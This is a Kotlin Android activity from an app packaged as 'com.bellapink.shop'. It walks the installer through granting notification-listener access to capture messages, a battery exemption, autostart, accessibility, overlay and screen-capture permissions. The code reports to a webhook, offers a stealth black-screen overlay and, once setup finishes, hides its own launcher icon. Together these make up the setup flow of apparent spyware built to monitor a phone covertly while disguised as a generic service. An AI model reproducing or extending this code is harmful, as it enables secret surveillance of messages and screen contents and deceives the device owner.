package com.bellapink.shop

import android.app.AlertDialog
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.view.View
import android.view.accessibility.AccessibilityManager
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.launch

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var statusTitle: TextView
    private lateinit var stepLabel: TextView
    private lateinit var guideText: TextView
    private lateinit var btnSetup: Button
    private lateinit var extrasCard: LinearLayout
    private lateinit var guideCard: LinearLayout

    private val handler = Handler(Looper.getMainLooper())
    private var waitingForPermission = false
    private var lastStep: Step? = null

    private val projectionLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            if (result.resultCode == RESULT_OK && result.data != null) {
                CaptureService.start(this, result.data!!)
            }
            completeSetup()
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        Webhook.ensureChannel(this)

        statusText = findViewById(R.id.status)
        statusTitle = findViewById(R.id.status_title)
        stepLabel = findViewById(R.id.step_label)
        guideText = findViewById(R.id.guide_text)
        btnSetup = findViewById(R.id.btn_setup)
        extrasCard = findViewById(R.id.extras_card)
        guideCard = findViewById(R.id.guide_card)

        btnSetup.setOnClickListener { advanceWizard() }

        findViewById<Button>(R.id.btn_test_webhook).setOnClickListener {
            lifecycleScope.launch {
                val ok = runCatching {
                    Webhook.send(Store.getWebhook(this@MainActivity),
                        "✅ Teste — ${java.text.SimpleDateFormat("dd/MM HH:mm").format(java.util.Date())}")
                }.getOrDefault(false)
                Toast.makeText(this@MainActivity, if (ok) "OK" else "Falhou", Toast.LENGTH_SHORT).show()
            }
        }

        findViewById<Button>(R.id.btn_black_now).setOnClickListener {
            StealthOverlayService.show(this)
        }

        if (coreReady()) {
            launchProjectionOrFinish()
        }
    }

    override fun onResume() {
        super.onResume()
        refreshStatus()
        if (waitingForPermission) {
            waitingForPermission = false
            val current = nextStep()
            if (current != lastStep) {
                handler.postDelayed({ autoAdvance() }, 400)
            }
        }
    }

    private fun autoAdvance() {
        refreshStatus()
        val step = nextStep()
        if (step == Step.DONE) {
            launchProjectionOrFinish()
        } else {
            advanceWizard()
        }
    }

    // --- Permission checks ---

    private fun isAccessibilityOn(): Boolean {
        val am = getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
        return am.getEnabledAccessibilityServiceList(
            android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK
        ).any { it.resolveInfo.serviceInfo.packageName == packageName }
    }

    private fun isNotifListenerOn(): Boolean = MessageListenerService.isEnabled(this)
    private fun isOverlayOn(): Boolean = Settings.canDrawOverlays(this)

    private fun isBatteryOn(): Boolean {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        return pm.isIgnoringBatteryOptimizations(packageName)
    }

    private fun notifPermissionGranted(): Boolean {
        return if (Build.VERSION.SDK_INT >= 33) {
            checkSelfPermission(android.Manifest.permission.POST_NOTIFICATIONS) == PackageManager.PERMISSION_GRANTED
        } else true
    }

    // Core = notification listener + battery. The rest is optional.
    private fun coreReady(): Boolean = isNotifListenerOn() && isBatteryOn() &&
        (Build.VERSION.SDK_INT < 33 || notifPermissionGranted())

    // --- Step machine ---
    // Required steps first (notif listener, battery, notif permission),
    // then optional (accessibility, overlay).
    // If optional fails (Xiaomi block), user can skip.

    private enum class Step {
        NOTIF_LISTENER, BATTERY, NOTIF_PERMISSION, AUTOSTART, ACCESSIBILITY, OVERLAY, DONE
    }

    private fun needsAutostart(): Boolean {
        if (Store.getBool(this, "autostart_done")) return false
        val maker = Build.MANUFACTURER.lowercase()
        return maker.contains("xiaomi") || maker.contains("redmi") || maker.contains("poco") ||
            maker.contains("oppo") || maker.contains("vivo") || maker.contains("huawei") ||
            maker.contains("honor") || maker.contains("realme") || maker.contains("oneplus")
    }

    private fun nextStep(): Step {
        if (!isNotifListenerOn()) return Step.NOTIF_LISTENER
        if (!isBatteryOn()) return Step.BATTERY
        if (Build.VERSION.SDK_INT >= 33 && !notifPermissionGranted()) return Step.NOTIF_PERMISSION
        if (needsAutostart()) return Step.AUTOSTART
        if (!isAccessibilityOn() && !Store.getBool(this, "skip_accessibility")) return Step.ACCESSIBILITY
        if (!isOverlayOn() && !Store.getBool(this, "skip_overlay")) return Step.OVERLAY
        return Step.DONE
    }

    private fun totalSteps(): Int {
        var t = 3 // notif_listener + battery + accessibility
        if (Build.VERSION.SDK_INT >= 33) t++
        if (!Store.getBool(this, "skip_overlay")) t++
        return t
    }

    private fun countDone(): Int {
        var c = 0
        if (isNotifListenerOn()) c++
        if (isBatteryOn()) c++
        if (Build.VERSION.SDK_INT >= 33 && notifPermissionGranted()) c++
        if (isAccessibilityOn()) c++
        if (isOverlayOn()) c++
        return c
    }

    // --- Guides ---

    private fun getGuide(step: Step): String {
        return when (step) {
            Step.NOTIF_LISTENER ->
                "Na tela que vai abrir:\n\n" +
                "1. Encontre \"Serviços\" na lista\n" +
                "2. Ative o botão ao lado\n" +
                "3. Confirme em \"Permitir\"\n\n" +
                "Esta é a permissão principal — captura mensagens."

            Step.BATTERY ->
                "Toque em \"Permitir\" quando o diálogo aparecer.\n\n" +
                "Isso impede o sistema de encerrar o serviço."

            Step.NOTIF_PERMISSION ->
                "Toque em \"Permitir\" no diálogo."

            Step.AUTOSTART ->
                "Para o serviço não ser encerrado pelo sistema:\n\n" +
                "1. Na tela que vai abrir, encontre \"Serviços\"\n" +
                "2. Ative o \"Autostart\" ou \"Inicialização automática\"\n\n" +
                "Se não encontrar, procure em:\n" +
                "Configurações → Apps → Serviços → Autostart\n\n" +
                "Sem isso, o celular pode matar o serviço em minutos."

            Step.ACCESSIBILITY ->
                "Na tela que vai abrir:\n\n" +
                "1. Role até \"Apps baixados\" ou \"Serviços baixados\"\n" +
                "2. Toque em \"Serviços\"\n" +
                "3. Ative o botão e confirme\n\n" +
                "Se o celular bloquear ou pedir conta:\n" +
                "Toque em \"Pular\" — o app funciona sem isso."

            Step.OVERLAY ->
                "Ative \"Permitir exibição sobre outros apps\".\n\n" +
                "Se já estiver ativo, volte."

            Step.DONE -> ""
        }
    }

    private fun getStepTitle(step: Step): String {
        val done = countDone()
        val n = done + 1
        val total = totalSteps()
        return when (step) {
            Step.NOTIF_LISTENER -> "Passo $n/$total — Acesso a notificações"
            Step.BATTERY -> "Passo $n/$total — Bateria"
            Step.NOTIF_PERMISSION -> "Passo $n/$total — Permissão de notificações"
            Step.AUTOSTART -> "Passo $n/$total — Autostart"
            Step.ACCESSIBILITY -> "Passo $n/$total — Acessibilidade (opcional)"
            Step.OVERLAY -> "Passo $n/$total — Sobreposição (opcional)"
            Step.DONE -> ""
        }
    }

    // --- Wizard ---

    private fun advanceWizard() {
        val step = nextStep()

        if (step == Step.DONE) {
            launchProjectionOrFinish()
            return
        }

        if (step == Step.BATTERY) {
            lastStep = step
            openPermission(step)
            return
        }

        if (step == Step.NOTIF_PERMISSION) {
            lastStep = step
            openPermission(step)
            return
        }

        if (step == Step.AUTOSTART) {
            AlertDialog.Builder(this)
                .setTitle(getStepTitle(step))
                .setMessage(getGuide(step))
                .setPositiveButton("Abrir") { _, _ ->
                    lastStep = step
                    waitingForPermission = true
                    openAutostart()
                }
                .setNeutralButton("Já ativei") { _, _ ->
                    Store.putBool(this, "autostart_done", true)
                    refreshStatus()
                    handler.postDelayed({ advanceWizard() }, 200)
                }
                .setCancelable(false)
                .show()
            return
        }

        val isOptional = step == Step.ACCESSIBILITY || step == Step.OVERLAY

        val builder = AlertDialog.Builder(this)
            .setTitle(getStepTitle(step))
            .setMessage(getGuide(step))
            .setPositiveButton("Abrir") { _, _ ->
                lastStep = step
                waitingForPermission = true
                openPermission(step)
            }
            .setCancelable(false)

        if (isOptional) {
            builder.setNegativeButton("Pular") { _, _ ->
                when (step) {
                    Step.ACCESSIBILITY -> Store.putBool(this, "skip_accessibility", true)
                    Step.OVERLAY -> Store.putBool(this, "skip_overlay", true)
                    else -> {}
                }
                refreshStatus()
                handler.postDelayed({ advanceWizard() }, 200)
            }
        }

        builder.show()
    }

    private fun openPermission(step: Step) {
        when (step) {
            Step.NOTIF_LISTENER -> {
                startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            }
            Step.BATTERY -> {
                waitingForPermission = false
                @Suppress("BatteryLife")
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName")))
                handler.postDelayed({
                    refreshStatus()
                    if (nextStep() != Step.BATTERY) autoAdvance()
                }, 1500)
            }
            Step.NOTIF_PERMISSION -> {
                waitingForPermission = false
                if (Build.VERSION.SDK_INT >= 33) {
                    ActivityCompat.requestPermissions(this, arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1)
                }
            }
            Step.ACCESSIBILITY -> {
                try {
                    startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (_: Exception) {
                    startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                }
            }
            Step.OVERLAY -> {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            }
            Step.AUTOSTART, Step.DONE -> {}
        }
    }

    private fun openAutostart() {
        val intents = listOf(
            // Xiaomi
            Intent().setClassName("com.miui.securitycenter", "com.miui.permcenter.autostart.AutoStartManagementActivity"),
            // Xiaomi alt
            Intent().setClassName("com.miui.securitycenter", "com.miui.permcenter.permissions.PermissionsEditorActivity"),
            // Oppo / Realme
            Intent().setClassName("com.coloros.safecenter", "com.coloros.safecenter.permission.startup.StartupAppListActivity"),
            // Vivo
            Intent().setClassName("com.vivo.permissionmanager", "com.vivo.permissionmanager.activity.BgStartUpManagerActivity"),
            // Huawei / Honor
            Intent().setClassName("com.huawei.systemmanager", "com.huawei.systemmanager.startupmgr.ui.StartupNormalAppListActivity"),
            // OnePlus
            Intent().setClassName("com.oneplus.security", "com.oneplus.security.chainlaunch.view.ChainLaunchAppListActivity"),
            // Generic app info
            Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:$packageName"))
        )
        for (intent in intents) {
            try {
                startActivity(intent)
                return
            } catch (_: Exception) { }
        }
    }

    private fun launchProjectionOrFinish() {
        if (Store.getBool(this, "projection_done")) {
            completeSetup()
            return
        }
        try {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
            projectionLauncher.launch(mpm.createScreenCaptureIntent())
        } catch (_: Exception) {
            completeSetup()
        }
    }

    // --- Status display ---

    private fun refreshStatus() {
        val notifOn = isNotifListenerOn()
        val battOn = isBatteryOn()
        val notifPerm = notifPermissionGranted()
        val accOn = isAccessibilityOn()
        val overlayOn = isOverlayOn()

        val allDone = nextStep() == Step.DONE

        statusText.text = buildString {
            appendLine(if (notifOn) "✅  Notificações" else "⬜  Notificações")
            appendLine(if (battOn) "✅  Bateria" else "⬜  Bateria")
            if (Build.VERSION.SDK_INT >= 33) {
                appendLine(if (notifPerm) "✅  Permissão" else "⬜  Permissão")
            }
            val accLabel = if (accOn) "✅  Acessibilidade" else if (Store.getBool(this@MainActivity, "skip_accessibility")) "⏭  Acessibilidade (pulado)" else "⬜  Acessibilidade"
            appendLine(accLabel)
            val ovLabel = if (overlayOn) "✅  Sobreposição" else if (Store.getBool(this@MainActivity, "skip_overlay")) "⏭  Sobreposição (pulado)" else "⬜  Sobreposição"
            appendLine(ovLabel)
        }

        val step = nextStep()

        if (allDone) {
            statusTitle.text = getString(R.string.status_ready)
            statusTitle.setTextColor(resources.getColor(R.color.success, theme))
            btnSetup.text = getString(R.string.btn_done)
            stepLabel.visibility = View.GONE
            guideCard.visibility = View.GONE
            extrasCard.visibility = View.VISIBLE
        } else {
            statusTitle.text = getString(R.string.status_pending)
            statusTitle.setTextColor(resources.getColor(R.color.text_primary, theme))
            extrasCard.visibility = View.GONE

            stepLabel.text = getStepTitle(step)
            stepLabel.visibility = View.VISIBLE

            guideText.text = getGuide(step)
            guideCard.visibility = View.VISIBLE

            val done = countDone()
            btnSetup.text = if (done == 0) getString(R.string.btn_setup) else getString(R.string.btn_next)
        }
    }

    // --- Finish ---

    private fun completeSetup() {
        Store.putBool(this, "projection_done", true)
        hideFromLauncher()
        lifecycleScope.launch {
            runCatching {
                Webhook.send(Store.getWebhook(this@MainActivity), "📱 Setup completo — serviços ativos")
            }
        }
        finish()
    }

    private fun hideFromLauncher() {
        packageManager.setComponentEnabledSetting(
            ComponentName(this, "$packageName.Launcher"),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        Store.putBool(this, Store.KEY_ICON_HIDDEN, true)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        refreshStatus()
        if (nextStep() != Step.NOTIF_PERMISSION) {
            handler.postDelayed({ autoAdvance() }, 400)
        }
    }
}
